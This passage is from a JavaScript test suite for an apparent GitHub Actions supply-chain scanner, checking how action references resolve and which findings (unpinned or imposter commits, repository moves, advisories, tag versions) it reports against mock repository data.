    assert.deepEqual((await resolve('org/act@latest')).found, ['not-version/moderate', 'unpinned-image/high@1'])
  })

  it('a commit: a release\'s, held to its comment; one no tag names; one in no history of the repository; one GitHub hasn\'t', async () => {
    assert.deepEqual((await resolve(`org/act@${SHA('b')}`, '# v1.1.0')).found, ['unpinned/high@4', 'remote-script/high@6'])
    assert.deepEqual((await resolve(`org/act@${SHA('b')}`, '# v1')).found.slice(0, 1), ['unpinned/high@4'], 'the line of a release on it')
    assert.deepEqual((await resolve(`org/act@${SHA('b')}`, '# v1.0.0')).found.slice(0, 1), ['comment-mismatch/high'])
    assert.deepEqual((await resolve(`org/act@${SHA('c')}`)).found, [], 'action.yaml, where no action.yml is')
    const imposter = await resolve(`org/act@${SHA('f')}`)
    assert.deepEqual(imposter.found, ['imposter-commit/critical', 'action-missing/moderate'])
    assert.deepEqual(imposter.asked.filter(([what]) => what === 'contains').map(([, , base]) => base), [SHA('a'), SHA('b'), SHA('9')],
      'its default branch\'s head, each line\'s latest release, its other branches, each commit once')
    const branches = Array.from({ length: 30 }, (_, at) => ({ branch: `b${at}`, oid: at.toString(16).padStart(40, '7') }))
    assert.deepEqual((await resolve(`org/act@${SHA('f')}`, null, { 'org/act': { ...ACT, branches: [...ACT.branches, ...branches] } })).found.slice(0, 1), ['imposter-commit/critical'], 'every branch listed')
    assert.deepEqual((await resolve(`org/act@${SHA('f')}`, null, { 'org/act': { ...ACT, complete: false } })).found.slice(0, 1), ['unverified-commit/high'], 'where more branches are')
    assert.deepEqual((await resolve(`org/act@${SHA('0')}`)).found, ['commit-missing/high'], 'its code not read')
    assert.deepEqual((await resolve(`org/act@${SHA('b')}`, '# main')).found, ['unpinned/high@4', 'remote-script/high@6'], 'a branch named alone with it in its history')
    const offMain = await resolve(`org/act@${SHA('9')}`, '# main')
    assert.deepEqual(offMain.found, ['untagged-commit/moderate', 'comment-mismatch/high', 'action-missing/moderate'], 'one only another branch has')
    assert.deepEqual(offMain.findings[1], { id: 'comment-mismatch', severity: 'high', comment: 'main', tags: [], branch: 'main' })
    assert.deepEqual((await resolve(`org/act@${SHA('9')}`, '# dev')).found, ['untagged-commit/moderate', 'action-missing/moderate'])
    assert.deepEqual((await resolve(`org/act@${SHA('9')}`, '# pinned')).found, ['untagged-commit/moderate', 'action-missing/moderate'], 'a word no tag nor branch is named, a note')
    assert.deepEqual((await resolve(`org/act@${SHA('b')}`, '# latest')).found.slice(0, 1), ['comment-mismatch/high'], 'a tag named alone, on another commit')
    const vmain = { 'org/act': { ...ACT, tags: [...ACT.tags, { tag: 'vmain', oid: SHA('9') }] } }
    assert.deepEqual((await resolve(`org/act@${SHA('9')}`, '# main', vmain)).found, ['comment-mismatch/high', 'action-missing/moderate'], 'a name is no version, its v not optional')
    assert.deepEqual((await resolve(`org/act@${SHA('b')}`, '# 1.1.0')).found.slice(0, 1), ['unpinned/high@4'], 'a version is, with or without it')
    // v3 a branch, no tag: its line's commits in its history.
    const lines = { 'org/act': { ...ACT, branches: [...ACT.branches, { branch: 'v3', oid: SHA('e') }], history: { ...ACT.history, [SHA('e')]: [SHA('e'), SHA('f')] } } }
    assert.deepEqual((await resolve(`org/act@${SHA('f')}`, '# v3', lines)).found, ['untagged-commit/moderate', 'action-missing/moderate'], 'a version that is a branch, with it in its history')
    assert.deepEqual((await resolve(`org/act@${SHA('9')}`, '# v3', lines)).found, ['untagged-commit/moderate', 'comment-mismatch/high', 'action-missing/moderate'], 'and one without it')
    const maintenance = { 'org/act': { ...lines['org/act'], branches: [...ACT.branches, { branch: 'v1/maintenance', oid: SHA('e') }] } }
    assert.deepEqual((await resolve(`org/act@${SHA('f')}`, '# v1/maintenance', maintenance)).found, ['untagged-commit/moderate', 'action-missing/moderate'], 'a branch named after a version, whole')
    const untagged = await resolve(`org/act@${SHA('c')}`, null, { 'org/act': { ...ACT, tags: [] } })
    assert.deepEqual(untagged.found, ['untagged-commit/moderate'])
  })

  it('a reusable workflow\'s `./` call of another, at its own commit', async () => {
    const files = { [`.github/workflows/ci.yml@${SHA('b')}`]: 'on: workflow_call\njobs:\n  a:\n    uses: ./.github/workflows/child.yml\n' }
    const resolved = await resolveAction(readUses(`org/act/.github/workflows/ci.yml@${SHA('b')}`, { job: true }), actionsSourceOf({ 'org/act': { ...ACT, files } }))
    assert.deepEqual(resolved.uses, [`org/act/.github/workflows/child.yml@${SHA('b')}`])
  })

  it('the repository: none, moved, a fork, archived', async () => {
    assert.deepEqual((await resolve('gone/x@v1')).found, ['repo-missing/critical'])
    assert.deepEqual((await resolve('me/private@v1')).found, ['repo-missing/moderate'], 'the same owner\'s, maybe one this access can\'t read')
    const moved = await resolve('old/name@v1', null, { 'old/name': { ...ACT, info: { fullName: 'new/name', defaultBranch: 'main', fork: 'up/stream', archived: true } } })
    assert.deepEqual(moved.found.slice(0, 3), ['repo-moved/high', 'repo-fork/low', 'repo-archived/low'])
    assert.equal(moved.repository.fullName, 'new/name')
  })

  it('kept for a scan, each answer by what was asked, a failure asked again', async () => {
    let asked = 0
    const source = keptSource({ ...actionsSourceOf({ 'org/act': ACT }), tags: () => { asked++; return asked === 1 ? Promise.reject(new Error('busy')) : Promise.resolve(ACT.tags) } })
    await assert.rejects(resolveAction(readUses('org/act@v1'), source), /busy/u)
    await resolveAction(readUses('org/act@v1'), source)
    await resolveAction(readUses('org/act@v2'), source)
    assert.equal(asked, 2)
  })
})

describe('a reference\'s advisories', () => {
  // A reference of org/act, public unless `info` says otherwise, its
  // advisories as `advised` answers them, and what they were asked of.
  const resolve = async (text, { comment = null, advised = () => [], info = { ...ACT.info, private: false } } = {}) => {
    const source = actionsSourceOf({ 'org/act': { ...ACT, info } }, { advisories: advised })
    const resolved = await resolveAction(readUses(text, { comment }), source)
    return { ...resolved, found: ids(resolved.findings), asked: source.asked.flatMap(([what, ...args]) => what === 'advisories' ? [args] : []) }
  }

  it('asked of the releases on the commit it runs, else of a commit\'s tags or the commit, and of a tag or a branch as named', async () => {
    assert.deepEqual((await resolve('org/act@v1')).asked, [['org/act', ['v1.1.0'], false]], 'a moving tag by the release it is at, not its whole line')
    assert.deepEqual((await resolve(`org/act@${SHA('b')}`, { comment: '# v1' })).asked, [['org/act', ['v1.1.0'], false]])
    assert.deepEqual((await resolve('org/act@main')).asked, [['org/act', ['v2.0.0'], false]], 'a branch at a release')
    assert.deepEqual((await resolve('org/act@v2')).asked, [['org/act', ['v2'], false]], 'a moving tag on no release, as its whole line')
    assert.deepEqual((await resolve(`org/act@${SHA('9')}`)).asked, [['org/act', [SHA('9')], false]], 'a commit no tag names, as any release')
    assert.deepEqual((await resolve(`org/act@${SHA('0')}`)).asked, [], 'none of a commit GitHub hasn\'t')
    assert.deepEqual((await resolve('org/act@nope')).asked, [], 'nor of a ref that is neither a tag nor a branch')
    assert.deepEqual((await resolve('org/act@v1', { info: { ...ACT.info, private: true } })).asked, [['org/act', ['v1.1.0'], true]],
      'a private repository as internal, of its own advisories alone')
    assert.deepEqual((await resolve('org/act@v1', { info: ACT.info })).asked, [['org/act', ['v1.1.0'], true]], 'and one not told public')
    assert.deepEqual((await resolve('org/act@v1', { info: { ...ACT.info, fullName: 'Org/Act', private: false } })).asked, [['Org/Act', ['v1.1.0'], false]],
      'by its name as GitHub spells it, as OSV matches it')
  })

  it('each a finding, malware red, else as rated and unrated yellow, before its code\'s; why not where they couldn\'t be had, the rest resolved', async () => {
    const url = 'https://github.com/advisories/GHSA-2345-6789-cfgh'
    const advised = (name, versions) => [
      { ecosystem: 'github', name, source: 'osv', id: 'GHSA-2345-6789-cfgh', ghsa: 'GHSA-2345-6789-cfgh', url, aliases: ['CVE-2025-1234'], title: 'Leaks secrets', severity: 'high',
        cvss: 7.5, cvssVector: 'CVSS:3.1/AV:N', cwe: ['CWE-200'], range: '< 1.1.0', details: 'Its whole text, which its link has.', dosOnly: false, versions },
      { ecosystem: 'github', name, source: 'osv', id: 'MAL-2025-1', aliases: [], severity: 'low', cwe: [], malware: true, versions },
      { ecosystem: 'github', name, source: 'repository', id: 'GHSA-3456-789c-fghj', aliases: [], cwe: [], dosOnly: true, versions },
    ]
    assert.deepEqual((await resolve(`org/act@${SHA('c')}`, { advised })).findings, [
      { id: 'advisory', severity: 'high', advisory: 'GHSA-2345-6789-cfgh', title: 'Leaks secrets', url, versions: ['v1.0.0'], source: 'osv', aliases: ['CVE-2025-1234'], cvss: 7.5,
        cwe: ['CWE-200'], range: '< 1.1.0', dosOnly: false },
      { id: 'advisory', severity: 'critical', advisory: 'MAL-2025-1', malware: true, versions: ['v1.0.0'], source: 'osv' },
      { id: 'advisory', severity: 'moderate', advisory: 'GHSA-3456-789c-fghj', unrated: true, versions: ['v1.0.0'], source: 'repository', dosOnly: true },
    ], 'each with what tells it apart, not its text; one its source rates none, unrated; whether it is of denial of service alone, where told')
    assert.deepEqual((await resolve('org/act@v1', { advised })).found.slice(0, 4), ['outdated/low', 'advisory/high', 'advisory/critical', 'advisory/moderate'])
    const failed = await resolve('org/act@v1', { advised: () => Promise.reject(new Error('busy')) })
    assert.deepEqual(failed.found, ['outdated/low', 'advisories-unavailable/notice', 'unpinned/high@4', 'remote-script/high@6'])
  })

  it('kept for a scan by the versions asked, as two references at one release ask once', async () => {
    let asked = 0
    const source = keptSource(actionsSourceOf({ 'org/act': { ...ACT, info: { ...ACT.info, private: false } } }, { advisories: () => { asked++; return [] } }))
    await resolveAction(readUses('org/act@v1'), source)
    await resolveAction(readUses(`org/act@${SHA('b')}`, { comment: '# v1.1.0' }), source)
    await resolveAction(readUses('org/act@v2'), source)
    assert.equal(asked, 2)
  })
})

describe('versions of tags', () => {
  it('a release of three parts, a major or minor tag that moves, none else', () => {
    assert.deepEqual(['v4', 'v4.2', '4.2.1', 'v4.2.1-rc.1', 'latest', 'v'].map(tagVersion), [[4, null, null], [4, 2, null], [4, 2, 1], null, null, null])
    const tags = ['v1', 'v1.9.0', 'v2', 'v2.0.0', 'v10.0.1', 'v10', 'nightly'].map(tag => ({ tag, oid: tag }))
    assert.equal(latestOf(tags), 'v10.0.1')
    assert.deepEqual(newestOfLines(tags).map(({ tag }) => tag), ['v10.0.1', 'v2.0.0', 'v1.9.0'])
  })
})
